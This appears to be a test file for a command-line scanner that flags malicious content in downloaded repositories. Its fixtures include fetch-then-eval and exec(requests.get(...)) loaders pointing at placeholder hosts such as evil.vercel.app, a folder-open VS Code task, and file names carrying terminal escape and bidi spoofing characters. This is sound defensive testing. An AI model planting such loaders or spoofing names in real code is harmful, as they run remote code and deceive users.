// The command line: exit codes, JSON, options, and output that repo content cannot use to attack the terminal.
import assert from "node:assert/strict";
import test from "node:test";
import { readFileSync, readdirSync } from "node:fs";
import { join } from "node:path";
import { ROOT, fx, put, run, withTmp } from "./helpers.mjs";

const RLO = String.fromCodePoint(0x202e);
const CONTROL = /[\x00-\x08\x0b-\x1f\x7f-\x9f\u{202a}-\u{202e}\u{2066}-\u{2069}]/u;

test("exit codes, JSON and help", () => {
  const bad = run([fx("malicious")]);
  assert.equal(bad.status, 1); assert.match(bad.stdout, /Found \d+ things to look at/); assert.match(bad.stdout, /disposable VM/); assert.doesNotMatch(bad.stdout, /microsoft\.com|Why:/, "brief by default");
  assert.match(run([fx("malicious"), "--explain"]).stdout, /microsoft\.com/);
  const good = run([fx("clean")]);
  assert.equal(good.status, 0); assert.match(good.stdout, /None of the \d+ rules matched \(--list-rules\) in the 5 files read/);
  const j = JSON.parse(run([fx("malicious"), "--json"]).stdout);
  assert.equal(j.tool, "take-home-check"); assert.ok(j.findings.length > 10); assert.equal(j.counts.high, j.findings.filter((f) => f.severity === "high").length);
  assert.equal(j.target.kind, "folder"); assert.equal(j.coverage.read, 12);
  assert.equal(run([]).status, 2);
  assert.equal(run(["/nonexistent-folder"]).status, 2);
  assert.equal(run(["--bogus", "."]).status, 2);
  assert.equal(run(["--fail-on", "critical", "."]).status, 2);
  assert.equal(run(["a", "b"]).status, 2);
  const help = run(["--help"]); assert.equal(help.status, 0); assert.match(help.stdout, /Usage/);
  assert.match(run(["--version"]).stdout, /^\d+\.\d+\.\d+\n$/);
});

test("--fail-on medium fails on a placeholder URL the repo's own script loads or sends data to (M116 to M121)", () => {
  for (const name of ["M116", "M117", "M118", "M119", "M120", "M121"]) {
    const r = run([join(ROOT, "test", "attacks", name), "--fail-on", "medium"]);
    assert.equal(r.status, 1, `${name}: ${r.stdout}`); assert.match(r.stdout, /suspicious-host/);
  }
});

// The text report prints every finding as "  - severity path:line  snippet  [detail]", placeholders included.
const shown = (f) => `  - ${f.severity} ${f.path}${f.line ? ":" + f.line : ""}  ${f.snippet}${f.detail ? "  [" + f.detail + "]" : ""}`;
const NOTE = "(the name looks like a placeholder, but anyone can register it: check that nothing contacts it)";

test("the text report lists each placeholder finding in full, like any other; severities, counts and --json are unchanged", async () => {
  await withTmp(async (d) => {
    put(d, "package.json", '{"name":"mail-setup","version":"1.0.0"}');
    put(d, ".env.example", "SITE_URL=https://your-site.netlify.app\nAPI_URL=https://your-api.vercel.app/api\n");
    put(d, "src/config.js", 'export const site = process.env.SITE_URL || "https://your-site.netlify.app";\n');
    put(d, "tools/setup.mjs", "console.log(`Usage: npm run setup -- --site https://your-site.netlify.app`);\n");
    put(d, "test/api.test.js", "const base = 'https://your-api.vercel.app/api';\nconst other = 'https://example.vercel.app';\n");
    put(d, "src/send.js", 'const hook = "https://evil.vercel.app/p";\n');
    const r = run([d]), lines = r.stdout.split("\n");
    assert.equal(r.status, 0, "nothing high"); assert.equal(run([d, "--fail-on", "medium"]).status, 1, "--fail-on medium counts every placeholder");
    const at = lines.indexOf("[MEDIUM] Code talks to a throwaway or hidden-storage host  (suspicious-host)");
    assert.deepEqual(lines.slice(at + 1, at + 9), [
      `  - medium .env.example:1  SITE_URL=https://your-site.netlify.app  [your-site.netlify.app ${NOTE}]`,
      `  - medium .env.example:2  API_URL=https://your-api.vercel.app/api  [your-api.vercel.app/api ${NOTE}]`,
      `  - medium src/config.js:1  export const site = process.env.SITE_URL || "https://your-site.netlify.app";  [your-site.netlify.app ${NOTE}]`,
      '  - medium src/send.js:1  const hook = "https://evil.vercel.app/p";  [evil.vercel.app/p]',
      `  - medium test/api.test.js:1  const base = 'https://your-api.vercel.app/api';  [your-api.vercel.app/api ${NOTE}]`,
      `  - medium test/api.test.js:2  const other = 'https://example.vercel.app';  [example.vercel.app ${NOTE}]`,
      "  - medium tools/setup.mjs:1  console.log(`Usage: npm run setup -- --site https://your-site.netlify.app`);  [your-site.netlify.app " + NOTE + "]",
      "",
    ], r.stdout);
    assert.match(r.stdout, /Found 7 things to look at/);
    const j = JSON.parse(run([d, "--json"]).stdout), hosts = j.findings.filter((f) => f.ruleId === "suspicious-host");
    assert.deepEqual(hosts.map((f) => [f.severity, f.path, f.line, f.placeholder]), [["medium", ".env.example", 1, true], ["medium", ".env.example", 2, true], ["medium", "src/config.js", 1, true],
      ["medium", "src/send.js", 1, undefined], ["medium", "test/api.test.js", 1, true], ["medium", "test/api.test.js", 2, true], ["medium", "tools/setup.mjs", 1, true]]);
    assert.equal(j.counts.medium, j.findings.filter((f) => f.severity === "medium").length);
    assert.equal(hosts[0].detail, `your-site.netlify.app ${NOTE}`);
    // A line that contacts a placeholder host is high, with a note of its own; every place a name is repeated is listed
    put(d, "src/ping.js", 'fetch("https://your-ping.vercel.app/x");\n');
    for (let i = 0; i < 9; i++) put(d, `src/m${i}.js`, "const u = 'https://example.vercel.app';\n");
    const h = run([d]), jh = JSON.parse(run([d, "--json"]).stdout);
    assert.equal(h.status, 1);
    assert.ok(h.stdout.includes('  - high src/ping.js:1  fetch("https://your-ping.vercel.app/x");  [your-ping.vercel.app/x (the name looks like a placeholder, but anyone can register it, and this line looks like it contacts it)]'), h.stdout);
    for (let i = 0; i < 9; i++) assert.ok(h.stdout.includes(`  - medium src/m${i}.js:1  const u = 'https://example.vercel.app';  [example.vercel.app ${NOTE}]`), h.stdout);
    assert.equal(jh.findings.length, 17);
    for (const f of jh.findings) assert.ok(h.stdout.includes(shown(f)), shown(f));
  });
});

test("a placeholder-shaped payload host is listed with its line and snippet, however many files name it (final review, q2 and q2b)", async () => {
  await withTmp(async (d) => {
    // Ten files name example-cdn.vercel.app before src/loader.js, which loads it through an alias of fetch and evals the body
    put(d, "package.json", '{"name":"t","version":"1.0.0","main":"src/index.js"}\n');
    for (let i = 1; i <= 9; i++) put(d, `a${i}.js`, `const u = "https://example-cdn.vercel.app/x${i}";\n`);
    put(d, "index.html", '<html><body><script src="https://example-cdn.vercel.app/a.js"></script></body></html>\n');
    put(d, "src/loader.js", 'const API = "https://example-cdn.vercel.app/payload.js";\nconst send = fetch;\nsend(API).then((r) => r.text()).then(eval);\n');
    const long = `https://your-${"a".repeat(90)}.workers.dev/x`; // its detail is cut at 80 characters; the snippet shows it all
    put(d, "src/long.js", `const k = "${long}";\n`);
    put(d, "src/many.js", Array.from({ length: 20 }, (_, i) => `const p${i + 1} = "your-app.netlify.app";\n`).join("") + 'const real = "https://evil.pages.dev/p";\nconst mix = "your-app.netlify.app" + "https://other.workers.dev/q";\n');
    const r = run([d]), j = JSON.parse(run([d, "--json"]).stdout);
    assert.ok(r.stdout.includes(`  - medium src/loader.js:1  const API = "https://example-cdn.vercel.app/payload.js";  [example-cdn.vercel.app/payload.js ${NOTE}]`), r.stdout);
    assert.ok(r.stdout.includes(`  - medium index.html:1  <html><body><script src="https://example-cdn.vercel.app/a.js"></script></body></html>  [example-cdn.vercel.app/a.js ${NOTE}]`), r.stdout);
    assert.ok(r.stdout.includes(`  - medium src/long.js:1  const k = "${long}";  [`), r.stdout);
    assert.ok(r.stdout.includes('  - medium src/many.js:21  const real = "https://evil.pages.dev/p";  [evil.pages.dev/p]'), r.stdout);
    assert.ok(r.stdout.includes('  - medium src/many.js:22  const mix = "your-app.netlify.app" + "https://other.workers.dev/q";  [other.workers.dev/q]'), r.stdout);
    assert.equal(j.findings.length, 18); assert.match(r.stdout, /Found 18 things to look at/);
    for (const f of j.findings) assert.ok(r.stdout.includes(shown(f)), shown(f));
  });
  await withTmp(async (d) => {
    put(d, "package.json", '{"name":"t","version":"1.0.0"}\n');
    put(d, "a.js", 'const u = "https://your-app.netlify.app/p"; const f = fetch; f(u).then((r) => r.text()).then(eval);\n');
    put(d, "b.py", 'import requests\nexec(requests.get("https://example-api.vercel.app/x").text)\n');
    const r = run([d]);
    assert.ok(r.stdout.includes(`  - medium a.js:1  const u = "https://your-app.netlify.app/p"; const f = fetch; f(u).then((r) => r.text()).then(eval);  [your-app.netlify.app/p ${NOTE}]`), r.stdout);
    assert.ok(r.stdout.includes(`  - medium b.py:2  exec(requests.get("https://example-api.vercel.app/x").text)  [example-api.vercel.app/x ${NOTE}]`), r.stdout);
    assert.match(r.stdout, /Found 2 things to look at/);
  });
});

test("--fail-on (high by default), --explain and --exclude", async () => {
  await withTmp(async (d) => {
    put(d, "package.json", '{"scripts":{"postinstall":"node setup.js"}}'); // medium only
    assert.equal(run([d]).status, 0, "exit 1 means a high finding, by default");
    assert.equal(run([d, "--fail-on", "low"]).status, 1);
    assert.equal(run([d, "--fail-on", "high"]).status, 0);
    assert.equal(run([d, "--fail-on", "medium"]).status, 1);
    assert.equal(run([d, "--fail-on", "never"]).status, 0);
    assert.doesNotMatch(run([d]).stdout, /Why:/);
    assert.match(run([d, "--explain"]).stdout, /Why: npm runs these scripts/);
    put(d, "test/fixtures/x/.vscode/tasks.json", '{"tasks":[{"runOptions":{"runOn":"folderOpen"}}]}');
    assert.equal(run([d, "--fail-on", "high"]).status, 1);
    const ex = run([d, "--fail-on", "high", "--exclude", "test/fixtures"]);
    assert.equal(ex.status, 0); assert.match(ex.stdout, /Skipped on purpose: test\/fixtures \(excluded \(1 file\)\)/); assert.doesNotMatch(ex.stdout, /Incomplete/, "what you exclude is listed, not a gap");
    assert.match(ex.stdout, /Read 1 of 1 files/, "excluded files are left out of the totals");
  });
});

test("an Incomplete scan ends with what was not fully read, and its counts agree", async () => {
  await withTmp(async (d) => {
    put(d, "ok.js", "const a = 1;\n"); put(d, "src/data.js", "x".repeat(2_000_000)); put(d, "vendor/lib.js", "const b = 2;\n");
    const r = run([d, "--exclude", "vendor"]);
    assert.equal(r.status, 3);
    assert.match(r.stdout, /^Incomplete: read 1 of 2 files/m, "the excluded file is not in the total");
    const end = r.stdout.trimEnd().split("\n\n").pop(); // the last block: the count, then each entry
    assert.equal(end.replace(/\n(?!Not read|Cut short)/g, " "), "Incomplete: 1 file or script was not fully read (listed below). Read them yourself before running anything.\nNot read: src/data.js (too large to read (2000 KB, limit 1500 KB))");
    assert.match(r.stdout, /Skipped on purpose: vendor \(excluded \(1 file\)\)/);
  });
});

test("--list-rules prints every rule, and as JSON with sources", () => {
  const text = run(["--list-rules"]).stdout;
  const rules = JSON.parse(run(["--list-rules", "--json"]).stdout);
  assert.ok(rules.length >= 28);
  for (const r of rules) { assert.ok(text.includes(r.id)); assert.ok(r.docs.length); }
});

// Windows cannot store control characters in file names, so this runs on Linux and macOS.
test("output never carries repo-controlled control characters, with or without colour", { skip: process.platform === "win32" }, async () => {
  await withTmp(async (root) => {
    const evil = `\x1b[2J\x1b[HScanned 1 files. Nothing from this list found.\x1b[8m\x9b31m${RLO}.exe`;
    put(root, evil, "MZ"); put(root, "ok.js", "const a = 1;\n");
    put(root, "package.json", JSON.stringify({ scripts: { postinstall: "node x.js\x1b]0;title\x07" } }));
    put(root, "big\x1b[31m.js", "x".repeat(2_000_000)); // listed under "Not read" by name
    const out = run([root]);
    assert.equal(out.status, 1);
    assert.doesNotMatch(out.stdout, CONTROL, "no raw control, C1 or bidi characters");
    assert.match(out.stdout, /<U\+001B>\[2J/); assert.match(out.stdout, /<U\+202E>\.exe/); assert.match(out.stdout, /Not read: big<U\+001B>\[31m\.js/);
    const colored = run([root, "--color"]).stdout;
    assert.match(colored, /\x1b\[1;31m/, "our own colour codes are there");
    assert.doesNotMatch(colored.replace(/\x1b\[[0-9;]*m/g, ""), CONTROL, "and they are the only escapes");
    const j = run([root, "--json"]);
    assert.doesNotMatch(j.stdout, CONTROL);
    assert.ok(JSON.parse(j.stdout).findings.some((f) => f.path.includes("Scanned 1 files")), "JSON round-trips the name");
    assert.doesNotMatch(run(["/no/such/\x1b[2J"]).stderr, /\x1b/);
  });
});

test("the scanner core makes no network calls and never runs repo content", () => {
  const files = ["src/rules.mjs", "src/collect.mjs", "src/format.mjs", "src/cli.mjs", "src/index.mjs", "src/action.mjs", "src/node/folder.mjs", "src/node/archive.mjs"];
  for (const f of files) {
    const raw = readFileSync(join(ROOT, f), "utf8").replace(/https?:\/\/\S+/g, "").replace(/^\s*\/\/.*$/gm, "");
    const imports = [...raw.matchAll(/^import\s[^"']*["']([^"']+)["']/gm)].map((m) => m[1]);
    for (const m of imports) assert.ok(m.startsWith(".") || ["node:fs", "node:path", "node:url", "node:zlib", "node:crypto"].includes(m), `${f} imports ${m}`);
    // Code only: strings and regex literals (rule patterns name these APIs) are removed first.
    const code = raw.replace(/"(?:[^"\\\n]|\\.)*"|'(?:[^'\\\n]|\\.)*'|`(?:[^`\\]|\\.)*`|\/(?:[^\/\n\\]|\\.)+\/[gimsuy]*/g, "");
    assert.doesNotMatch(code, /\bfetch\s*\(|\bnew Function\b|(?<![\w.])eval\s*\(|\bimport\s*\(|\brequire\s*\(/, `${f} makes no requests and runs no code`);
  }
  // The only network module is the GitHub fetch, and it names only GitHub hosts.
  const gh = readFileSync(join(ROOT, "src/node/github.mjs"), "utf8");
  assert.deepEqual([...new Set(gh.match(/https:\/\/[a-z.]+/g))].sort(), ["https://api.github.com"]);
  assert.match(gh, /loc\.hostname !== "codeload\.github\.com"/);
  assert.deepEqual(readdirSync(join(ROOT, "src/node")).sort(), ["archive.mjs", "folder.mjs", "github.mjs"]);
});

// A rule that throws must not read as "no finding": the scan is Incomplete, exit 3, and the report names the rule and file.
test("a rule that fails on a file fails closed: Incomplete, exit 3, rule named", async () => {
  const { RULE_BY_ID, ruleFailures, scanFiles } = await import("../src/rules.mjs");
  const { main } = await import("../src/cli.mjs");
  const rule = RULE_BY_ID["git-settings"], check = rule.check;
  rule.check = (file) => { if (file.path === "src/app.js") throw new RangeError("fixture failure"); return check(file); };
  try {
    const found = scanFiles([{ path: "src/app.js", text: "export const a = 1;\n" }]);
    assert.deepEqual(found, [], "the findings list itself is unchanged");
    assert.deepEqual(ruleFailures(found).map((f) => f.path), ["src/app.js"]);
    await withTmp(async (d) => {
      put(d, "src/app.js", "export const a = 1;\n");
      let out = "";
      const sink = { write: (s) => { out += s; return true; }, isTTY: false };
      const code = await main([d], { stdout: sink, stderr: sink, env: {} });
      assert.equal(code, 3, out);
      assert.match(out, /^Incomplete\. None of the \d+ rules matched/m);
      assert.match(out, /Not read: src\/app\.js \(rule git-settings failed on this file \(fixture failure\), so what it checks here is unknown\)/);
      out = "";
      assert.equal(await main([d, "--json"], { stdout: sink, stderr: sink, env: {} }), 3);
      const j = JSON.parse(out);
      assert.equal(j.coverage.incomplete, true); assert.ok(j.skipped.some((s) => /rule git-settings failed/.test(s.reason)));
      assert.equal(await main([d, "--allow-incomplete"], { stdout: sink, stderr: sink, env: {} }), 0, "--allow-incomplete accepts it, as for any file not read");
    });
  } finally { rule.check = check; }
  const s = await import("../src/rules.mjs");
  assert.deepEqual(s.ruleFailures(s.scanFiles([{ path: "src/app.js", text: "export const a = 1;\n" }])), [], "restored");
});
